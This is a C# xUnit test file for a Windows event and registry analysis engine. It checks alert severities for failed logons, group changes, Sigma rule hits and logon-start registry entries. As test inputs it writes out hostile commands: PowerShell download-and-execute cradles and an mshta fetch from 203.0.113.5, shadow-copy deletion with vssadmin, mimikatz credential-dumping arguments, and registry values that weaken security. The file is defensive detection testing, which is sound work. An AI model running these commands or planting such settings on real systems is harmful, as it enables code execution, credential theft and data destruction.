using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using System.Text;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Infrastructure;
using LogAnalyzer.Infrastructure.Engines;
using LogAnalyzer.Infrastructure.Parsers;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>
    /// Wave 6, W5 finding 9: the analysis of the open session judges an event by its named fields, counts failed logons as a series, makes one alert out of events of the same
    /// kind and loses no hit of a rule.
    /// </summary>
    public class SessionAnalysisFieldsTests
    {
        private static List<DetectedIssue> Analyse(params ParsedEvent[] events) => new AnalysisEngine().AnalyzeEvents(events).ToList();

        private static bool Serious(DetectedIssue i) => i.Severity is "High" or "Critical";

        private static string Shown(IEnumerable<DetectedIssue> issues) => string.Join("\n", issues.Select(i => $"{i.Severity} {i.MitreTechniqueId} „{i.Title}”: {i.Explanation}"));

        private static string Encoded(string text) => Convert.ToBase64String(Encoding.Unicode.GetBytes(text));

        // ---------------------------------------------------------------- ordinary work

        [Fact]
        public void The_ordinary_command_lines_raise_nothing_serious()
        {
            var issues = Analyse(OrdinaryCommands.All.SelectMany(c => new[]
            {
                Started(OrdinaryCommands.ImageOf(c.Line), c.Line, OrdinaryCommands.Full(c.Parent)), SysmonStarted(OrdinaryCommands.ImageOf(c.Line), c.Line, OrdinaryCommands.Full(c.Parent)),
            }).ToArray());
            Assert.True(!issues.Any(Serious), Shown(issues.Where(Serious)));
        }

        [Fact]
        public void Words_planted_in_a_comment_a_file_name_or_a_document_raise_nothing()
        {
            var issues = Analyse(
                Script("# IEX (New-Object Net.WebClient).DownloadString('http://x/a'); sekurlsa::logonpasswords; vssadmin delete shadows /all\r\nGet-ChildItem C:\\Rapoarte"),
                Started(@"C:\Windows\System32\notepad.exe", @"notepad.exe ""C:\Users\user\Desktop\vssadmin delete shadows - powershell -enc bypass.txt"""),
                FileAccessed(@"D:\Kit\lsass.exe - note.txt", "0x1"), FileAccessed(@"D:\Kit\lsass.exe", "0x2", id: 4656),
                ServiceInstalled("mimikatz sekurlsa::logonpasswords updater", @"""C:\Program Files\App\updater.exe"" /svc"));
            Assert.True(issues.All(i => i.Severity is "Low" or "Info"), Shown(issues));
        }

        [Fact]
        public void Forty_ordinary_services_are_one_low_alert_that_names_them()
        {
            var events = Enumerable.Range(1, 40).Select(i => { var e = ServiceInstalled($"Serviciul {i:00}", $@"C:\Program Files\App{i:00}\svc.exe"); e.TimeCreated = T0.AddHours(i); return e; }).ToArray();
            var issue = Assert.Single(Analyse(events));
            Assert.Equal("Low", issue.Severity);
            Assert.Equal(40, issue.MatchCount);
            Assert.Equal(40, issue.RelatedEvents.Count);
            Assert.Contains("40 de evenimente", issue.Explanation);
            Assert.Contains("Serviciul 01", issue.Explanation);
            Assert.Contains("încă 30", issue.Explanation);
            Assert.Equal(T0.AddHours(1), issue.CreatedAt);
        }

        [Fact]
        public void The_same_service_written_in_two_logs_is_told_once()
        {
            var issue = Assert.Single(Analyse(ServiceInstalledAudit("AppSvc", @"C:\Program Files\App\svc.exe"), ServiceInstalled("AppSvc", @"C:\Program Files\App\svc.exe")));
            Assert.Equal("Low", issue.Severity);
            Assert.Equal(1, issue.MatchCount);
            // the System log was not loaded: the Security log alone still tells it, with the account that installed it
            var audit = Assert.Single(Analyse(ServiceInstalledAudit("AppSvc", @"C:\Program Files\App\svc.exe")));
            Assert.Equal("Low", audit.Severity);
            Assert.Contains("ana", audit.Explanation);
        }

        // ---------------------------------------------------------------- failed logons

        [Fact]
        public void One_mistyped_password_is_an_information_and_no_attack()
        {
            var failed = LogonFailed("ana", "192.0.2.10");
            var issue = Assert.Single(Analyse(failed));
            Assert.Equal("Info", issue.Severity);
            Assert.Equal("", issue.MitreTechniqueId);
            Assert.Same(failed, Assert.Single(issue.RelatedEvents));
            Assert.Equal(1, issue.MatchCount);
            Assert.DoesNotContain("Brute", issue.Title + issue.Explanation, StringComparison.OrdinalIgnoreCase);
        }

        [Fact]
        public void Mistyped_passwords_over_a_month_stay_one_information()
        {
            var issue = Assert.Single(Analyse(Enumerable.Range(0, 30).Select(day => LogonFailed(day % 2 == 0 ? "ana" : "bob", "192.0.2.10", day * 24 * 60)).ToArray()));
            Assert.Equal("Info", issue.Severity);
            Assert.Equal(30, issue.MatchCount);
            Assert.Contains("30 de autentificări eșuate", issue.Explanation);
        }

        [Fact]
        public void Six_failures_for_one_account_in_a_few_minutes_are_one_medium_alert()
        {
            var events = Enumerable.Range(0, 6).Select(m => LogonFailed("ana", "192.0.2.10", m)).ToArray();
            foreach (var given in new[] { events, events.Reverse().ToArray() })   // the database gives the newest first
            {
                var issue = Assert.Single(Analyse(given));
                Assert.Equal(("Medium", "T1110.001"), (issue.Severity, issue.MitreTechniqueId));
                Assert.Equal(6, issue.MatchCount);
                Assert.Contains("ana", issue.Explanation);
                Assert.Contains("192.0.2.10", issue.Explanation);
                Assert.Contains("6 autentificări eșuate", issue.Explanation);
                Assert.Equal(T0, issue.CreatedAt);
            }
        }

        [Fact]
        public void Many_accounts_from_one_address_are_one_high_alert()
        {
            var issue = Assert.Single(Analyse(Enumerable.Range(0, 24).Select(i => LogonFailed($"cont{i % 12:00}", "192.0.2.66", i / 4)).ToArray()));
            Assert.Equal(("High", "T1110.003"), (issue.Severity, issue.MitreTechniqueId));
            Assert.Equal(24, issue.MatchCount);
            Assert.Contains("12 conturi diferite", issue.Explanation);
        }

        [Fact]
        public void Refusals_of_a_right_password_are_not_guesses()
        {
            // a service whose account has an expired password asks again all day
            var issue = Assert.Single(Analyse(Enumerable.Range(0, 200).Select(m => LogonFailed("svc_backup", "192.0.2.10", m, "0xc0000071")).ToArray()));
            Assert.Equal("Info", issue.Severity);
            Assert.Equal(200, issue.MatchCount);
            Assert.Contains("parolă expirată", issue.Explanation);
        }

        // ---------------------------------------------------------------- accounts, groups, tools

        [Fact]
        public void A_group_change_is_told_with_its_group()
        {
            var issues = Analyse(
                GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Remote Desktop Users", "S-1-5-32-555"),
                GroupChanged(4732, "-", "S-1-5-21-1-2-3-1105", "Administrators", "S-1-5-32-544"),
                GroupChanged(4728, "CN=Ana,CN=Users,DC=lab,DC=local", "S-1-5-21-1-2-3-1105", "Domain Admins", "S-1-5-21-1-2-3-512", groupDomain: "LAB"));
            Assert.Equal("Low", issues.Single(i => i.Explanation.Contains("Remote Desktop Users")).Severity);
            Assert.Equal("Medium", issues.Single(i => i.Explanation.Contains("S-1-5-32-544")).Severity);
            Assert.Equal("Medium", issues.Single(i => i.Explanation.Contains("Domain Admins") && i.Explanation.Contains("4728")).Severity);
            Assert.DoesNotContain(issues, i => i.ComplianceTag.Contains("Domain Admin Control"));
        }

        [Fact]
        public void Real_attacks_are_still_seen_in_every_language()
        {
            foreach (var asWritten in new Func<ParsedEvent, ParsedEvent>[] { e => e, Translated })
            {
                Assert.Contains(Analyse(asWritten(Started(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet"))), i => i is { Severity: "Critical", MitreTechniqueId: "T1490" });
                Assert.Contains(Analyse(asWritten(Started(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -nop -w hidden -enc " + Encoded("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')")))),
                    i => i is { Severity: "High", MitreTechniqueId: "T1059.001" });
                Assert.Contains(Analyse(asWritten(AccountCreated("suport"))), i => i is { Severity: "Medium", MitreTechniqueId: "T1136.001" } && i.Explanation.Contains("suport"));
                Assert.Contains(Analyse(asWritten(FileAccessed(@"\Device\HarddiskVolume3\Windows\System32\lsass.exe", "0x1010", id: 4656, process: @"C:\Users\Public\mimikatz.exe", type: "Process"))), i => Serious(i) && i.MitreTechniqueId == "T1003.001");
            }
        }

        // ---------------------------------------------------------------- hits of the other rules

        [Fact]
        public void A_hit_of_a_Sigma_rule_is_kept_when_another_alert_has_the_same_technique()
        {
            var started = Started(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet");
            var other = SysmonStarted(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /for=C: /quiet");
            var engine = new AnalysisEngine();
            var issues = engine.AnalyzeEvents([started, other]).ToList();
            var rule = engine.SigmaEngine.Rules.Single(r => r.MitreTechnique == "T1490");
            Assert.Equal(2, rule.MatchCount);
            foreach (var e in new[] { started, other })
                Assert.Contains(issues, i => i.RelatedEvents.Contains(e) && i.Explanation.Contains(rule.Title));
        }

        [Fact]
        public void Every_event_a_Sigma_rule_matches_is_held_by_an_alert_that_names_the_rule()
        {
            var events = new[]
            {
                Started(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet"), LogCleared(1102, "Security"), LogCleared(104, "Application"),
                Started(@"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "powershell.exe -EncodedCommand " + Encoded("Get-Service | Out-Null")),
                Row(20102, "Triage-Drivers", "<Driver><Name>X</Name><Path>C:\\Windows\\System32\\drivers\\x.sys</Path><IsSigned>False</IsSigned></Driver>", "Critical"),
                Row(20105, "Triage-Defender", "<DefenderExclusion><Path>C:\\Baze</Path><Process></Process></DefenderExclusion>", "Critical"),
                FileAccessed(@"\Device\HarddiskVolume3\Windows\System32\lsass.exe", "0x1010", process: @"C:\Users\Public\a.exe", type: "Process"),
                LoggedOn("ana", 2),
            };
            var engine = new AnalysisEngine();
            var issues = engine.AnalyzeEvents(events).ToList();
            foreach (var rule in engine.SigmaEngine.Rules)
            {
                var matched = events.Where(rule.MatchPredicate).ToList();
                Assert.True(matched.Count > 0, "nothing for " + rule.Title);
                Assert.Equal(matched.Count, rule.MatchCount);
                Assert.All(matched, e => Assert.True(issues.Any(i => i.RelatedEvents.Contains(e) && i.Explanation.Contains(rule.Title)), $"{rule.Title} / {e.EventId}\n{Shown(issues)}"));
            }
        }

        private static ParsedEvent Row(int id, string provider, string xml, string level = "Info") =>
            new() { EventId = id, ProviderName = provider, MachineName = Host, TimeCreated = T0, Level = level, Message = "[Triere]", XmlData = xml };

        [Fact]
        public void An_event_only_a_Sigma_rule_matches_gets_the_alert_of_that_rule()
        {
            var logon = LoggedOn("ana", 2);
            var engine = new AnalysisEngine();
            var rule = engine.SigmaEngine.Rules.Single(r => r.MitreTechnique == "T1490");
            rule.MatchPredicate = e => ReferenceEquals(e, logon);
            var issues = engine.AnalyzeEvents([logon, Started(@"C:\Windows\System32\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")]).ToList();
            var own = issues.Single(i => i.Title.StartsWith("[Sigma]", StringComparison.Ordinal));
            Assert.Contains(rule.Title, own.Title);
            Assert.Same(logon, Assert.Single(own.RelatedEvents));
            Assert.Contains(issues, i => i.MitreTechniqueId == "T1490" && i.Severity == "Critical");
        }

        [Fact]
        public void A_text_rule_reads_only_what_was_run_and_its_hits_are_named()
        {
            // the words of the password tool in a script that looks for them: no alert may call it an attack
            var search = Script("Select-String -Path C:\\Jurnale\\*.log -Pattern 'sekurlsa::logonpasswords','DownloadString('");
            Assert.True(!Analyse(search).Any(Serious), Shown(Analyse(search)));
            Assert.Contains(Analyse(search), i => i.RelatedEvents.Contains(search) && (i.Title + i.Explanation).Contains("Mimikatz_Credential_Dumper_Strings"));
            Assert.All(Analyse(search), i => Assert.Equal("", i.MitreTechniqueId));   // a word is not the use of a technique
            // the tool itself, under another name: one alert, and it names the text rule too
            var tool = Started(@"C:\Users\user\Desktop\a.exe", @"a.exe ""privilege::debug"" ""sekurlsa::logonpasswords"" exit");
            var issue = Assert.Single(Analyse(tool), i => i.MitreTechniqueId == "T1003.001");
            Assert.Equal("High", issue.Severity);
            Assert.Contains("Mimikatz_Credential_Dumper_Strings", issue.Explanation);
        }

        // ---------------------------------------------------------------- registry

        private static List<DetectedIssue> Registry(params string[] lines)
        {
            var file = Path.Combine(Path.GetTempPath(), "w5-" + Guid.NewGuid().ToString("N") + ".reg");
            File.WriteAllLines(file, lines.Prepend("Windows Registry Editor Version 5.00"));
            try { return new AnalysisEngine().AnalyzeRegistry(new OfflineRegistryParser().ParseRegFile(file).ToList()).ToList(); }
            finally { File.Delete(file); }
        }

        private const string Run = @"[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run]", RunOnce = @"[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\RunOnce]";

        [Theory]
        [InlineData(@"[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System]", @"""EnableLUA""=dword:00000000", @"""EnableLUA""=dword:00000001", "High")]
        [InlineData(@"[HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Control\SecurityProviders\WDigest]", @"""UseLogonCredential""=dword:00000001", @"""UseLogonCredential""=dword:00000000", "High")]
        [InlineData(@"[HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender]", @"""DisableAntiSpyware""=dword:00000001", @"""DisableAntiSpyware""=dword:00000000", "High")]
        [InlineData(@"[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows Defender]", @"""DisableAntiSpyware""=dword:00000001", @"""DisableAntiSpyware""=dword:00000000", "Medium")]   // no policy: another antivirus may be installed
        [InlineData(@"[HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp]", @"""UserAuthentication""=dword:00000000", @"""UserAuthentication""=dword:00000001", "Medium")]
        public void A_setting_is_read_as_a_number_from_an_exported_file(string key, string weak, string normal, string severity)
        {
            var issue = Assert.Single(Registry(key, weak));
            Assert.Equal(severity, issue.Severity);
            Assert.NotEmpty(issue.ComplianceTag);
            Assert.Empty(Registry(key, normal));
        }

        [Fact]
        public void A_neighbour_of_a_setting_is_not_the_setting()
        {
            Assert.Empty(Registry(@"[HKEY_LOCAL_MACHINE\SYSTEM\ControlSet001\Control\SecurityProviders\WDigest]", @"""UseLogonCredentialOld""=dword:00000001", @"""UseLogonCredential""=dword:00000010"));
            Assert.Empty(Registry(@"[HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU]", @"""a""=""cmd.exe\\1"""));
            Assert.Empty(Registry(@"[HKEY_LOCAL_MACHINE\SOFTWARE\Classes\exefile\shell\runas\command]", @"""x""=""cmd.exe /c powershell"""));
        }

        [Fact]
        public void Ordinary_programs_started_at_logon_raise_nothing_serious()
        {
            var issues = Registry(Run,
                @"""OneDrive""=""\""C:\\Users\\user\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\"" /background""",
                @"""SecurityHealth""=""%windir%\\system32\\SecurityHealthSystray.exe""",
                @"""com.squirrel.Teams.Teams""=""C:\\Users\\user\\AppData\\Local\\Microsoft\\Teams\\Update.exe --processStart \""Teams.exe\""""",
                RunOnce,
                @"""Delete Cached Update Binary""=""C:\\Windows\\system32\\cmd.exe /q /c del /q \""C:\\Users\\user\\AppData\\Local\\Microsoft\\OneDrive\\Update\\OneDriveSetup.exe\""""",
                @"""Uninstall 24.201.1006.0005""=""C:\\Windows\\system32\\cmd.exe /q /c rmdir /s /q \""C:\\Users\\user\\AppData\\Local\\Microsoft\\OneDrive\\24.201.1006.0005\""""");
            Assert.Empty(issues);
            // an institution that maps its drives with a script: mild, and told as what it is
            var script = Assert.Single(Registry(Run, @"""Unitati""=""powershell.exe -ExecutionPolicy Bypass -File C:\\Scripturi\\unitati.ps1"""));
            Assert.Equal("Low", script.Severity);
        }

        [Theory]
        [InlineData(@"""x""=""powershell.exe -w hidden -c \""IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')\""""", "High")]
        [InlineData(@"""x""=""mshta.exe http://203.0.113.5/a.hta""", "High")]
        [InlineData(@"""x""=""wscript.exe C:\\Users\\user\\AppData\\Roaming\\upd.vbs""", "Medium")]
        [InlineData(@"""x""=""C:\\Users\\user\\AppData\\Local\\Temp\\svch0st.exe""", "Medium")]
        [InlineData(@"""x""=""\""C:\\Users\\user\\Downloads\\a b.exe\""""", "Medium")]
        public void A_suspicious_start_at_logon_is_seen(string value, string severity)
        {
            foreach (var key in new[] { Run, RunOnce })
            {
                var issue = Assert.Single(Registry(key, value));
                Assert.True(severity == issue.Severity, Shown([issue]));
                Assert.Contains("„x”", issue.Explanation);
            }
        }
    }
}
